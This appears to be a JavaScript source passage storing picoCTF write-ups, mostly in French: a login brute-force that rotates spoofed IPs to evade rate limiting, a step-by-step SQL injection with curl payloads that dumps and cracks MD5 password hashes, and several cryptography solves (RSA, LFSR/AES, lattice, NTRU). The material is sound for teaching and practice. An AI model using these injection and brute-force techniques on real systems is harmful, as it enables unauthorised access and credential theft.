- lecture de \`creds-dump.txt\`,
- bruteforce du login,
- rotation d'IP spoofees,
- extraction automatique du flag.

Execution:
\`\`\`bash
python3 solve.py "http://candy-mountain.picoctf.net:58697"
\`\`\`

Sortie obtenue:
\`\`\`text
[1/100] invalid: rora:winner1
[2/100] invalid: birendra:rumble
[+] Valid credentials: khalid:sting
[+] Flag: picoCTF{f00l_7h4t_l1m1t3r_011089cc}
\`\`\`

## Credentials valides
- Username: \`khalid\`
- Password: \`sting\`

## Flag
\`\`\`text
picoCTF{f00l_7h4t_l1m1t3r_011089cc}
\`\`\`

## Pourquoi l'attaque fonctionne
La protection suppose qu'une IP represente un attaquant unique et fixe. En pratique, ce n'est pas fiable:
- IP facilement variable (reseaux, proxies, entetes mal traites),
- pas de limitation par compte cible,
- pas de defense cumulative (captcha progressif, verrouillage intelligent, reputation, etc.).

Resultat: la limitation peut etre contournee et le credential stuffing redevient faisable.

## Remediation recommandee
1. Ne jamais se baser uniquement sur l'IP pour limiter les tentatives.
2. Ajouter une limite par compte (\`username\`) et par compte + IP.
3. Ajouter un delai exponentiel/captcha apres plusieurs echecs.
4. Journaliser et alerter les patterns d'attaque (tentatives multiples multi-IP).
5. Utiliser un vrai composant de rate limiting cote reverse proxy/WAF avec configuration stricte.
6. Durcir la logique d'authentification (MFA, anti-automation, password policy, lockouts intelligents).

## Conclusion
Ce challenge illustre un cas classique: une protection anti brute-force **incomplete** (IP only) donne un faux sentiment de securite. En automatisant des tentatives avec rotation d'IP apparente, on trouve rapidement les credentials valides et on recupere le flag.
`
writeupContents["SQLmap1"] = `# Sql Map1 Writeup

## Challenge

- Name: \`Sql Map1\`
- Category: Web Exploitation
- Points: \`300\`
- URL: \`http://lonely-island.picoctf.net:57023/\`

Challenge text summary:

- A login portal is exposed.
- The hint says the search box is interesting.
- The hint also says passwords are stored with MD5 and suggests CrackStation.

The goal is to become a legitimate user and retrieve the real flag.

## Initial Recon

Open the landing page:

\`\`\`bash
curl -sS -i http://lonely-island.picoctf.net:57023/
\`\`\`

The page shows:

- \`index.php\` as the login page
- \`register.php\` for account creation

The login form posts to \`login.php\`.

## Create a Test Account

Because the search feature is likely behind authentication, first create a disposable account.

\`\`\`bash
curl -sS -c cookies.txt -b cookies.txt \\
  -X POST \\
  -d 'username=tester12345&password=pass123' \\
  http://lonely-island.picoctf.net:57023/register.php -i
\`\`\`

Then log in:

\`\`\`bash
curl -sS -c cookies.txt -b cookies.txt \\
  -X POST \\
  -d 'username=tester12345&password=pass123' \\
  http://lonely-island.picoctf.net:57023/login.php -i
\`\`\`

The response redirects to:

\`\`\`text
Location: vuln.php
\`\`\`

This is the vulnerable page.

## Identify the Vulnerable Parameter

Request the page:

\`\`\`bash
curl -sS -b cookies.txt http://lonely-island.picoctf.net:57023/vuln.php
\`\`\`

The HTML form reveals:

\`\`\`html
<form method="GET" action="vuln.php">
  <input type="text" name="q" value="" placeholder="search term" />
</form>
\`\`\`

So the injectable parameter is:

- \`q\`

## Confirm SQL Injection

Test a classic boolean payload:

\`\`\`bash
curl -sS -b cookies.txt \\
  'http://lonely-island.picoctf.net:57023/vuln.php?q=%27%20OR%201=1--%20-'
\`\`\`

Decoded payload:

\`\`\`sql
' OR 1=1-- -
\`\`\`

This returns many rows, which confirms SQL injection.

The output also leaks that the backend uses SQLite. When the wrong number of columns is used, the application prints:

\`\`\`text
SQLite3::query(): Unable to prepare statement
\`\`\`

## Determine Column Count

Try \`ORDER BY\`:

\`\`\`bash
curl -sS -b cookies.txt \\
  'http://lonely-island.picoctf.net:57023/vuln.php?q=%27%20ORDER%20BY%202--%20-'
\`\`\`

This works.

\`\`\`bash
curl -sS -b cookies.txt \\
  'http://lonely-island.picoctf.net:57023/vuln.php?q=%27%20ORDER%20BY%203--%20-'
\`\`\`

This fails with:

\`\`\`text
1st ORDER BY term out of range - should be between 1 and 2
\`\`\`

So the original query returns exactly \`2\` columns.

## Verify UNION Injection

Use a 2-column \`UNION SELECT\`:

\`\`\`bash
curl -sS -b cookies.txt \\
  'http://lonely-island.picoctf.net:57023/vuln.php?q=%27%20UNION%20SELECT%201,2--%20-'
\`\`\`

The page renders:

\`\`\`text
1 : 2
\`\`\`

So both columns are reflected in the HTML and can be used for extraction.

## Enumerate Tables

Since this is SQLite, enumerate the schema through \`sqlite_master\`:

\`\`\`bash
curl -sS -b cookies.txt \\
  'http://lonely-island.picoctf.net:57023/vuln.php?q=%27%20UNION%20SELECT%20name,sql%20FROM%20sqlite_master%20WHERE%20type=%27table%27--%20-'
\`\`\`

Relevant results:

\`\`\`text
flags : CREATE TABLE flags (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    key TEXT NOT NULL UNIQUE,
    value TEXT NOT NULL
)

users : CREATE TABLE users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT NOT NULL UNIQUE,
    password TEXT NOT NULL
)
\`\`\`

At this point, there are two obvious paths:

1. Dump the \`flags\` table directly
2. Dump the \`users\` table, crack a password, and log in as the intended user

The hints strongly suggest the intended path is to recover an MD5 password, so continue with \`users\`.

## Dump Usernames and Password Hashes

\`\`\`bash
curl -sS -b cookies.txt \\
  'http://lonely-island.picoctf.net:57023/vuln.php?q=%27%20UNION%20SELECT%20username,password%20FROM%20users--%20-'
\`\`\`

Recovered entries:

\`\`\`text
admin       : 5a9a79d9fa477ed163b89088681672c9
ctf-player  : 7a67ab5872843b22b5e14511867c4e43
ghost       : 8d2379c40704bed972e55680be2355e2
malicious   : a669d60c31ad3d05b9e453c8576c7aab
noaccess    : 83806b490e28a7f8e6662646cbdbff1a
suspicious  : eb1f3ba6901c65d9b2e09a38f560758b
\`\`\`

Also confirm the user IDs:

\`\`\`bash
curl -sS -b cookies.txt \\
  'http://lonely-island.picoctf.net:57023/vuln.php?q=%27%20UNION%20SELECT%20id,username%20FROM%20users--%20-'
\`\`\`

Results:

\`\`\`text
1 : ctf-player
2 : noaccess
3 : suspicious
4 : malicious
5 : ghost
6 : admin
\`\`\`

## Crack the MD5 Hash

The hint explicitly mentions MD5 and CrackStation. Offline cracking with \`rockyou\` also works.

Example with Python and \`rockyou.txt\`:

\`\`\`python
import tarfile
import hashlib

target = "7a67ab5872843b22b5e14511867c4e43"

with tarfile.open("/opt/SecLists/Passwords/Leaked-Databases/rockyou.txt.tar.gz", "r:gz") as tf:
    f = tf.extractfile("rockyou.txt")
    for raw in f:
        pw = raw.rstrip(b"\\r\\n")
        if hashlib.md5(pw).hexdigest() == target:
            print(pw.decode("latin-1"))
            break
\`\`\`

Recovered password:

\`\`\`text
ctf-player : dyesebel
\`\`\`

This is the only clearly useful crack needed for the challenge.

## Log In as the Legitimate User

Now authenticate with the recovered credentials:

\`\`\`bash
curl -sS -c ctf.cookies -b ctf.cookies \\
  -X POST \\
  -d 'username=ctf-player&password=dyesebel' \\
  http://lonely-island.picoctf.net:57023/login.php -i
\`\`\`

The response redirects to:

\`\`\`text
Location: secret.php
\`\`\`

That is the indicator that \`ctf-player\` is the intended account.

## Retrieve the Flag

Visit the protected page:

\`\`\`bash
curl -sS -b ctf.cookies http://lonely-island.picoctf.net:57023/secret.php
\`\`\`

The page shows:

\`\`\`html
<pre>picoCTF{F0uNd_s3cr3T_K3y_f0R_w3_&lt;&gt;}</pre>
\`\`\`

Decoded flag:

\`\`\`text
picoCTF{F0uNd_s3cr3T_K3y_f0R_w3_<>}
\`\`\`

## Final Flag

\`\`\`text
picoCTF{F0uNd_s3cr3T_K3y_f0R_w3_<>}
\`\`\`

## Minimal Exploit Chain

If you want the shortest practical path:

1. Register a throwaway user.
2. Log in and reach \`vuln.php\`.
3. Dump users with:

\`\`\`sql
' UNION SELECT username,password FROM users-- -
\`\`\`

4. Crack:

\`\`\`text
7a67ab5872843b22b5e14511867c4e43 -> dyesebel
\`\`\`

5. Log in as:

\`\`\`text
ctf-player / dyesebel
\`\`\`

6. Open \`secret.php\` and read the flag.

## Notes

- The app is vulnerable because user input in the search box is concatenated directly into an SQL query.
- Error messages are not suppressed, which leaks backend details and simplifies exploitation.
- Passwords stored as unsalted MD5 are weak and crackable with public wordlists.
- Even though fake flags are present in the \`flags\` table, the real flag is only shown after authenticating as the intended user.
`
writeupContents["ClusterRSA"] = `# ClusterRSA (picoCTF) - Writeup detaillee

## Enonce

Challenge:

- Nom: \`ClusterRSA\`
- Points: \`400\`
- Auteur: \`Yahaya Meddy\`
- Indice principal: RSA "plus crowded than usual" (donc probablement plus de 2 facteurs premiers).

Fichiers/donnees:

- \`message.txt\`
- Debug info: \`[u:776089 e:79 p:107237 c:702 i:298204]\`

Contenu de \`message.txt\`:

\`\`\`text
n = 8749002899132047699790752490331099938058737706735201354674975134719667510377522805717156720453193651
e = 65537
ct = 3891158515405030211396309867177046660195995913985068178988858029936868358096672572274111514200511662
\`\`\`

## Idee

RSA classique utilise:

- \`n = p * q\` (2 nombres premiers)

Ici, l'indice "crowded/cluster" suggere une variante multi-prime:

- \`n = p1 * p2 * ... * pk\` avec \`k > 2\`

Dans ce cas, on decrypte de la meme facon, mais avec:

- \`phi(n) = (p1-1)(p2-1)...(pk-1)\`
- \`d = e^{-1} mod phi(n)\`
- \`m = ct^d mod n\`

## Etape 1 - Factoriser \`n\`

\`n\` est factorise en 4 facteurs premiers:

1. \`9671406556917033397931773\`
2. \`9671406556917033398314601\`
3. \`9671406556917033398439721\`
4. \`9671406556917033398454847\`

Outil utilise pour obtenir ces facteurs:

- \`FactorDB\` via son API HTTP.
- Commande:

\`\`\`bash
curl -s "http://factordb.com/api?query=8749002899132047699790752490331099938058737706735201354674975134719667510377522805717156720453193651"
\`\`\`

Puis verification locale du produit des facteurs (pour valider que c'est bien le \`n\` du challenge).

Verification:

\`\`\`python
from math import prod

factors = [
    9671406556917033397931773,
    9671406556917033398314601,
    9671406556917033398439721,
    9671406556917033398454847,
]

n = 8749002899132047699790752490331099938058737706735201354674975134719667510377522805717156720453193651
print(prod(factors) == n)  # True
\`\`\`

## Etape 2 - Calculer \`phi(n)\` puis \`d\`

\`\`\`python
from sympy import mod_inverse

e = 65537
phi = 1
for p in factors:
    phi *= (p - 1)

d = mod_inverse(e, phi)
\`\`\`

## Etape 3 - Dechiffrer \`ct\`

\`\`\`python
from Crypto.Util.number import long_to_bytes

ct = 3891158515405030211396309867177046660195995913985068178988858029936868358096672572274111514200511662
m = pow(ct, d, n)
flag = long_to_bytes(m)
print(flag)
\`\`\`

Sortie:

\`\`\`text
b'picoCTF{mul71_rsa_0f2cedbf}'
\`\`\`

## Script complet (reproductible)

\`\`\`python
from math import prod
from sympy import mod_inverse
from Crypto.Util.number import long_to_bytes

n = 8749002899132047699790752490331099938058737706735201354674975134719667510377522805717156720453193651
e = 65537
ct = 3891158515405030211396309867177046660195995913985068178988858029936868358096672572274111514200511662

factors = [
    9671406556917033397931773,
    9671406556917033398314601,
    9671406556917033398439721,
    9671406556917033398454847,
]

assert prod(factors) == n

phi = 1
for p in factors:
    phi *= (p - 1)

d = mod_inverse(e, phi)
m = pow(ct, d, n)

print(long_to_bytes(m).decode())
\`\`\`

## Flag

\`picoCTF{mul71_rsa_0f2cedbf}\`

## Notes sur le debug info

Les valeurs debug (\`u, e, p, c, i\`) ne sont pas necessaires pour recuperer la flag une fois \`n\` factorise.  
Le point cle du challenge est surtout de reconnaitre que le schema est du RSA multi-prime.
`
writeupContents["Cryptomaze"] = `# CTF Writeup — cryptomaze
**Author:** K1llTh3m  
**Challenge:** cryptomaze  
**Category:** Cryptography  
**Points:** 100  
**Challenge Author:** Sabine Gisagara  
**Platform:** picoCTF  

---

## 🧩 Description

> In this challenge, you are tasked with recovering a hidden flag that has been encrypted using a combination of **Linear Feedback Shift Register (LFSR)** and **AES encryption**. The LFSR is used to derive a key for AES encryption, making it crucial to understand its workings to decrypt the message.

We are given a file \`output.txt\` containing:
- The **initial state** of the LFSR (64 bits)
- The **taps** used by the LFSR
- The **encrypted flag** in hexadecimal format

---

## 📁 Given File — \`output.txt\`

\`\`\`
LFSR Initial State:
[0, 0, 1, 0, 0, 1, 0, 1, 1, 1, 1, 0, 1, 1, 0, 0, 1, 0, 0, 1, 0, 1, 1, 0,
 1, 0, 0, 1, 0, 1, 0, 1, 0, 1, 0, 0, 1, 1, 0, 1, 1, 0, 0, 0, 1, 0, 1, 1,
 1, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 1, 1, 0, 1, 1]

LFSR Taps:
[63, 61, 60, 58]

Encrypted Flag:
8f0e6d0f5b0dc1db201948b9e0cebd8f9195f08c0c8364a8741150da8e5bc72838338e7e04fbddef0c6260a4eb758417
\`\`\`

---

## 🧠 Concepts à comprendre

### Qu'est-ce qu'un LFSR ?

Un **Linear Feedback Shift Register (LFSR)** est un registre à décalage dont le bit d'entrée est une fonction linéaire (XOR) de son état précédent. Il est souvent utilisé en cryptographie pour générer des suites pseudo-aléatoires.

\`\`\`
État initial: [b0, b1, b2, ..., b63]

Chaque cycle :
  1. On lit b0 (bit de sortie)
  2. On calcule le feedback = b_tap1 XOR b_tap2 XOR b_tap3 XOR b_tap4
  3. On décale tous les bits vers la gauche
  4. On insère le feedback à la fin
\`\`\`

**Schéma visuel :**

\`\`\`
┌────┬────┬────┬────┬─────┬────┬────┐
│ b0 │ b1 │ b2 │ b3 │ ... │b62 │b63 │
└──┬─┴────┴────┴────┴──┬──┴──┬─┴──┬─┘
   │ (sortie)          │     │    │
   ▼            tap[58]┘ tap[60] tap[61]
                                   │
                        XOR ◄──────┘ tap[63]
                         │
                         ▼ (feedback inséré en fin)
\`\`\`

Les taps utilisés ici sont : **[63, 61, 60, 58]**

---

### Qu'est-ce qu'AES-ECB ?

**AES (Advanced Encryption Standard)** est un algorithme de chiffrement symétrique par blocs de 128 bits.

**ECB (Electronic CodeBook)** est le mode le plus simple : chaque bloc de 16 octets est chiffré indépendamment avec la même clé.

\`\`\`
Plaintext block  →  [AES-ECB + Key]  →  Ciphertext block
\`\`\`

---

## 🔍 Analyse de l'attaque

### Étape 1 — Générer 128 bits avec le LFSR

La clue donnée dans les hints :
> *Use the LFSR's initial state and taps to generate a 128-bit sequence.*

On fait tourner le LFSR pendant **128 cycles** et on collecte les bits de sortie (le bit \`b0\` à chaque cycle).

\`\`\`python
state = [0, 0, 1, 0, 0, 1, ...]  # 64 bits initiaux
taps  = [63, 61, 60, 58]

key_bits = []
for _ in range(128):
    key_bits.append(state[0])           # bit de sortie
    feedback = 0
    for tap in taps:
        feedback ^= state[tap]          # XOR des positions de tap
    state = state[1:] + [feedback]      # décalage + insertion du feedback
\`\`\`

**Résultat :** une séquence de 128 bits pseudo-aléatoires dérivée de l'état initial.

---

### Étape 2 — Construire la clé AES (16 octets)

> *Grouping the bits into 8-bit chunks (16 chunks in total). Converting each chunk from binary to a byte to form the AES key.*

On regroupe les 128 bits par paquets de 8, puis on convertit chaque groupe en un octet :

\`\`\`python
key = bytes(
    int(''.join(map(str, key_bits[i:i+8])), 2)
    for i in range(0, 128, 8)
)
\`\`\`

**Clé obtenue :** \`25ec96954d8bc45b2d7798a9fa0e1236\`

---

### Étape 3 — Déchiffrement AES-ECB

On convertit le flag chiffré de hex en bytes, puis on déchiffre en AES-ECB avec la clé générée :

\`\`\`python
from Crypto.Cipher import AES

encrypted_flag = bytes.fromhex(
    "8f0e6d0f5b0dc1db201948b9e0cebd8f"
    "9195f08c0c8364a8741150da8e5bc728"
    "38338e7e04fbddef0c6260a4eb758417"
)

cipher = AES.new(key, AES.MODE_ECB)
decrypted = cipher.decrypt(encrypted_flag)
print(decrypted)
\`\`\`

**Sortie :**
\`\`\`
b'picoCTF{scr8mbledt_flvg_7eb8c19e}\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f\\x0f'
\`\`\`

> Les \`\\x0f\` en fin de message sont du **padding PKCS#7** : 15 octets de valeur \`0x0F\` pour compléter le dernier bloc AES à 16 octets.

---

## 💻 Script complet

\`\`\`python
from Crypto.Cipher import AES

# --- Données du challenge ---
state = [
    0, 0, 1, 0, 0, 1, 0, 1, 1, 1, 1, 0, 1, 1, 0, 0,
    1, 0, 0, 1, 0, 1, 1, 0, 1, 0, 0, 1, 0, 1, 0, 1,
    0, 1, 0, 0, 1, 1, 0, 1, 1, 0, 0, 0, 1, 0, 1, 1,
    1, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 1, 1, 0, 1, 1
]
taps = [63, 61, 60, 58]
encrypted_flag = bytes.fromhex(
    "8f0e6d0f5b0dc1db201948b9e0cebd8f"
    "9195f08c0c8364a8741150da8e5bc728"
    "38338e7e04fbddef0c6260a4eb758417"
)

# --- Étape 1 : Générer 128 bits via le LFSR ---
key_bits = []
for _ in range(128):
    key_bits.append(state[0])
    feedback = 0
    for tap in taps:
        feedback ^= state[tap]
    state = state[1:] + [feedback]

# --- Étape 2 : Construire la clé AES (16 octets) ---
key = bytes(
    int(''.join(map(str, key_bits[i:i+8])), 2)
    for i in range(0, 128, 8)
)
print(f"[*] AES Key (hex) : {key.hex()}")

# --- Étape 3 : Déchiffrement AES-ECB ---
cipher = AES.new(key, AES.MODE_ECB)
decrypted = cipher.decrypt(encrypted_flag)

# Suppression du padding PKCS#7
flag = decrypted.rstrip(b'\\x0f').decode()
print(f"[+] FLAG : {flag}")
\`\`\`

---

## ✅ Flag

\`\`\`
picoCTF{scr8mbledt_flvg_7eb8c19e}
\`\`\`

---

## 📝 Résumé des étapes

| Étape | Action | Résultat |
|-------|--------|----------|
| 1 | Exécuter le LFSR 128 fois | 128 bits pseudo-aléatoires |
| 2 | Regrouper en 16 octets | Clé AES : \`25ec96954d8bc45b2d7798a9fa0e1236\` |
| 3 | Déchiffrer en AES-ECB | Flag en clair |

---

## 🔐 Leçons apprises

- Un LFSR seul n'est **pas cryptographiquement sûr** : avec suffisamment de bits de sortie, l'état initial peut être reconstruit (algorithme de Berlekamp-Massey).
- Utiliser un LFSR pour générer une clé AES est **une mauvaise pratique** : si le registre est court (ici 64 bits), l'espace des états est trop petit pour résister à une attaque par force brute.
- AES-ECB est également **déconseillé** pour les données structurées, car des blocs identiques produisent des chiffrés identiques.

---

*Writeup rédigé par **K1llTh3m***
`
writeupContents["Black Cobra"] = `# Black Cobra Pepper — picoCTF Writeup
**By K1llTh3m**  
**Category:** Cryptography  
**Points:** 200  
**Flag:** \`picoCTF{spi1cy!}\`

---

## 📋 Challenge Description

> i like peppers.

**Files provided:**
- \`chall.py\` — the encryption script
- \`output.txt\` — two lines of ciphertext

**Hints given:**
1. Does this remind you of any other popular encryption?
2. What purpose does the s-box serve?

---

## 🔍 Step 1 — Understanding the Code

En lisant \`chall.py\`, on reconnaît immédiatement une tentative d'implémentation d'**AES-128** (Advanced Encryption Standard) avec une structure classique :

- \`gen_keys()\` — génération des sous-clés (key schedule)
- \`to_matrix()\` / \`from_matrix()\` — conversion entre hex et matrice 4x4
- \`sub_bytes()\` — substitution des octets via une S-box
- \`shift_rows()\` — décalage des lignes
- \`mix_columns()\` — mélange des colonnes (multiplication dans GF(2⁸))
- \`AES()\` — la fonction de chiffrement principale (10 rounds)

Le script chiffre deux valeurs :
- Un **plaintext connu** : \`pt1 = "72616e646f6d64617461313131313131"\` (\`"randomdata111111"\`)
- Le **flag** (inconnu)

Et affiche les deux ciphertexts dans \`output.txt\` :
\`\`\`
d7481d89f1aaf5a857f56edd2ae8994c   ← AES(pt1, key)
8c7d66558130eb5796d131beb43c9934   ← AES(flag, key)
\`\`\`

---

## 🐛 Step 2 — Identifier la Vulnérabilité

En examinant attentivement les fonctions, on remarque quelque chose d'**extrêmement suspect** :

\`\`\`python
def sub_bytes(state):
    return state          # ← IDENTITÉ, ne fait rien !

def sub_word(word):
    return word           # ← IDENTITÉ, ne fait rien !

def rcon(word):
    return word           # ← IDENTITÉ, ne fait rien !
\`\`\`

Ces trois fonctions sont des **fonctions identité** — elles retournent leur entrée sans aucune modification.

### Pourquoi c'est critique ?

Dans AES standard :
| Fonction | Rôle réel |
|---|---|
| \`sub_bytes\` | Substitution non-linéaire via S-box (8-bit lookup table) |
| \`sub_word\` | Même substitution, appliquée dans le key schedule |
| \`rcon\` | XOR avec des constantes de round (round constants) |

La **S-box** est le seul composant qui apporte la **non-linéarité** dans AES. C'est elle qui garantit la résistance aux attaques algébriques. Sans elle :

> **Le chiffrement devient entièrement linéaire sur GF(2).**

Tout n'est plus que des opérations **XOR** et des **permutations** (ShiftRows, MixColumns sont des opérations linéaires sur GF(2⁸)).

---

## 🧮 Step 3 — Exploiter la Linéarité

### Propriété fondamentale

Puisque le cipher ne contient aucune non-linéarité, il vérifie la propriété suivante :

\`\`\`
AES(pt, key) = AES(pt, 0) ⊕ AES(0, key)
\`\`\`

**Vérification empirique :**
\`\`\`python
zero = "00000000000000000000000000000000"
key_test = "deadbeefdeadbeefdeadbeefdeadbeef"

AES(pt, 0) XOR AES(0, key) = 1da6d2ec66f92370fa52c6f1daf628d9
AES(pt, key)               = 1da6d2ec66f92370fa52c6f1daf628d9
# ✅ Identiques → linéarité confirmée
\`\`\`

### Démarche de récupération du flag

On dispose de :
- \`pt1\` = plaintext connu
- \`ct1 = AES(pt1, key)\` = premier ciphertext
- \`ct2 = AES(flag, key)\` = deuxième ciphertext

**Étape 1 — Isoler \`AES(0, key)\` :**

\`\`\`
ct1 = AES(pt1, key) = AES(pt1, 0) ⊕ AES(0, key)
           ↓
AES(0, key) = ct1 ⊕ AES(pt1, 0)
\`\`\`

On peut calculer \`AES(pt1, 0)\` facilement (clé nulle connue).

**Étape 2 — Isoler \`AES(flag, 0)\` :**

\`\`\`
ct2 = AES(flag, key) = AES(flag, 0) ⊕ AES(0, key)
           ↓
AES(flag, 0) = ct2 ⊕ AES(0, key)
\`\`\`

**Étape 3 — Déchiffrer sans connaître la clé :**

\`\`\`
flag = AES_decrypt(AES(flag, 0), key=0)
\`\`\`

On déchiffre \`AES(flag, 0)\` avec la clé nulle — sans jamais avoir besoin de connaître la vraie clé !

---

## 💻 Step 4 — Implémentation du Solve

\`\`\`python
from pwn import xor

pt1 = "72616e646f6d64617461313131313131"
ct1 = "d7481d89f1aaf5a857f56edd2ae8994c"
ct2 = "8c7d66558130eb5796d131beb43c9934"
zero = "00000000000000000000000000000000"

# Étape 1 : calculer AES(0, key)
aes_pt1_0 = AES(pt1, zero)
aes_0_key = xor(bytes.fromhex(ct1), bytes.fromhex(aes_pt1_0)).hex()

# Étape 2 : calculer AES(flag, 0)
aes_flag_0 = xor(bytes.fromhex(ct2), bytes.fromhex(aes_0_key)).hex()

# Étape 3 : déchiffrer avec clé nulle
flag_hex = AES_decrypt(aes_flag_0, zero)
flag = bytes.fromhex(flag_hex)
print(flag)
# b'picoCTF{spi1cy!}'
\`\`\`

> ⚠️ Pour que \`AES_decrypt\` fonctionne, il faut implémenter les opérations inverses :
> - \`inv_shift_rows()\` — décalage inverse des lignes
> - \`inv_mix_columns()\` — multiplication par la matrice inverse dans GF(2⁸)

---

## 🎯 Step 5 — Résultat

\`\`\`
flag hex : 7069636f4354467b737069316379217d
flag     : picoCTF{spi1cy!}
\`\`\`

---

## 📚 Leçons à Retenir

### Pourquoi la S-box est indispensable dans AES ?

| Propriété | Avec S-box | Sans S-box (ce challenge) |
|---|---|---|
| Non-linéarité | ✅ Garantie | ❌ Absente |
| Résistance aux attaques linéaires | ✅ | ❌ |
| Résistance aux attaques différentielles | ✅ | ❌ |
| Résistance aux known-plaintext attacks | ✅ | ❌ |
| Sécurité globale | ✅ | ❌ Totalement cassé |

### Ce challenge illustre :
1. **L'importance de chaque composant cryptographique** — supprimer un seul élément peut ruiner toute la sécurité.
2. **Les attaques sur les chiffrements linéaires** — sans non-linéarité, un cipher est trivial à casser avec un seul known-plaintext.
3. **Known-Plaintext Attack (KPA)** — avoir accès à un seul couple (plaintext, ciphertext) suffit à déchiffrer tout message arbitraire.

---

## 🔑 Flag

\`\`\`
picoCTF{spi1cy!}
\`\`\`

---

*Writeup by **K1llTh3m** — picoCTF — Black Cobra Pepper (200pts)*
`
writeupContents["MSSAdvance"] = `# picoCTF - MSS_ADVANCE Revenge (400 pts) Writeup

## Challenge Summary

We are given:

- [\`chall.py\`](/Users/wizard/Desktop/picot/crypto/mssadvance/chall.py)
- [\`output.txt\`](/Users/wizard/Desktop/picot/crypto/mssadvance/output.txt)
- Hint: **"What are lattices?"**

The script builds a degree-29 polynomial over \`Z_p\`:

\`f(x) = c0*x^29 + c1*x^28 + ... + c29 (mod p)\`

with:

- \`c0 = bytes_to_long(SHA256(flag))\`
- \`c{i+1} = bytes_to_long(SHA256(long_to_bytes(c{i})))\` for 29 steps

Then it outputs 20 pairs \`(x_i, y_i)\` where \`y_i = f(x_i) mod p\`.
Finally it encrypts the flag with \`AES-CBC(key=MASTER_KEY, iv=0)\`.

## Key Observation

Unknowns are the 30 coefficients \`c0..c29\`, but each coefficient is only 256 bits (from SHA-256), while \`p\` is a 1024-bit prime.

So we have modular equations:

\`A * c = y (mod p)\`

where:

- \`A\` is \`20 x 30\`, entries \`A[i,j] = x_i^(29-j) mod p\`
- \`c\` is the unknown 30-vector of small integers (256-bit)
- \`y\` is known 20-vector

This is a bounded modular linear system, ideal for a **lattice + closest vector** attack.

## Lattice Construction

Rewrite each equation with integer carries \`k_i\`:

\`A*c + p*k = y\`

Build a lattice in dimension \`30 + 20 = 50\` with row basis:

- For each coefficient index \`j\` (0..29): row has \`1\` at position \`j\`, and column \`30+i\` contains \`A[i,j]\`
- For each carry index \`i\` (0..19): row has \`p\` at position \`30+i\`

Target vector:

\`t = (0,...,0, y_0,...,y_19)\`

A lattice vector close to \`t\` has shape:

\`(c, A*c + p*k)\`

If recovered correctly, tail equals \`y\` exactly modulo \`p\`, and head gives the coefficients.

## Practical Solve Strategy

1. Parse \`p\`, \`pairs\`, and ciphertext from \`output.txt\`
2. Build matrix \`A\`
3. Build lattice basis \`B\` (row-oriented for \`fpylll\`)
4. Run LLL reduction
5. Run Babai nearest-plane (\`CVP.babai\`) to get a near solution
6. Extract candidate \`c0\`
7. Regenerate full SHA-256 coefficient chain from \`c0\`
8. Verify all 20 polynomial equations
9. Use \`c0\` as AES key to decrypt the ciphertext

In this instance, Babai recovered a vector where 29/30 coefficients matched directly, and the hash-chain check fixed the final mismatch.

## Solver (Python)

\`\`\`python
import ast, re, hashlib
from pathlib import Path
from fpylll import IntegerMatrix, LLL, CVP
from Crypto.Util.number import long_to_bytes
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

text = Path("output.txt").read_text()
p = int(re.search(r"p = (\\d+)", text).group(1))
pairs = ast.literal_eval(re.search(r"pairs = (\\[.*\\])\\nenc_flag", text, re.S).group(1))
iv_hex, ct_hex = ast.literal_eval(re.search(r"enc_flag = (\\(.*\\))", text).group(1))

m, n = len(pairs), 30
A, y = [], []
for x, yy in pairs:
    A.append([pow(x, deg, p) for deg in range(29, -1, -1)])
    y.append(yy)

D = n + m
B = IntegerMatrix(D, D)

# Row basis:
for j in range(n):
    B[j, j] = 1
    for i in range(m):
        B[j, n + i] = A[i][j]
for i in range(m):
    B[n + i, n + i] = p

LLL.reduction(B, delta=0.99)
target = [0] * n + y
v = CVP.babai(B, target)

coeff_guess = [int(v[j] % p) for j in range(n)]

# Rebuild exact coeff chain from c0 using SHA-256 relation:
coeff = [coeff_guess[0]]
for _ in range(29):
    coeff.append(int.from_bytes(hashlib.sha256(long_to_bytes(coeff[-1])).digest(), "big"))

# Validate equations:
for i, row in enumerate(A):
    lhs = sum((row[j] * coeff[j]) % p for j in range(n)) % p
    assert lhs == y[i], f"equation {i} failed"

key = coeff[0].to_bytes(32, "big")
pt = unpad(AES.new(key, AES.MODE_CBC, bytes.fromhex(iv_hex)).decrypt(bytes.fromhex(ct_hex)), 16)
print(pt.decode())
\`\`\`

## Final Flag

\`picoCTF{MSS_Advance_but_we_brought_it_back_and_made_it_harder!!!}\`

## Why This Works

- The system is underdetermined modulo \`p\` (\`20\` equations, \`30\` unknowns), but unknowns are restricted to small (256-bit) values.
- Lattice methods exploit this size bound to find the intended small solution.
- The SHA-256 coefficient chain gives a strong structural check and lets us recover the exact coefficient sequence once \`c0\` is known.
`
writeupContents["Nottrue"] = `# Not TRUe (picoCTF) — Writeup détaillé

## Énoncé
Challenge crypto type NTRU/lattice.
Fichiers fournis:
- \`encrypt.py\`
- \`public.txt\`

Données publiques:
- \`N = 48\`
- \`p = 3\`
- \`q = 509\`
- \`h\` (clé publique)
- \`ct\` (liste de blocs chiffrés)

Indice:
> « This is a lattice based cryptosystem. Is there a lattice attack that allows you to compute the private key given the public information? »

La direction est claire: **attaque par réseau (lattice reduction / LLL)** pour retrouver la clé privée NTRU.

---

## 1. Comprendre le schéma dans \`encrypt.py\`

Le code implémente un NTRU simplifié sur l’anneau:
\\[
R = \\mathbb{Z}[x]/(x^N - 1),\\quad N=48
\\]

Paramètres:
- petit module: \`p = 3\`
- grand module: \`q = 509\`

### Génération des clés
Le code choisit des polynômes ternaires \`f, g\` (coeffs dans \\{-1,0,1\\}) jusqu’à ce que \`f\` soit inversible mod \`p\` et mod \`q\`.
Puis:
\\[
h = p\\,f^{-1}g \\pmod q
\\]

### Chiffrement
Pour un bloc message binaire \`m\` (coeffs 0/1):
\\[
c = p\\,h\\,r + m \\pmod q
\\]
avec \`r\` ternaire aléatoire.

### Déchiffrement (idée)
Si on connaît \`f\`:
\\[
a = f c = p g r + f m \\pmod q
\\]
Comme coefficients petits, la réduction centrée permet de retrouver \`a\` en entiers « petits », puis mod \`p\`:
\\[
a \\bmod p = f m \\bmod p
\\]
et donc:
\\[
m = f_p^{-1} a \\bmod p
\\]

---

## 2. Équation utile pour l’attaque

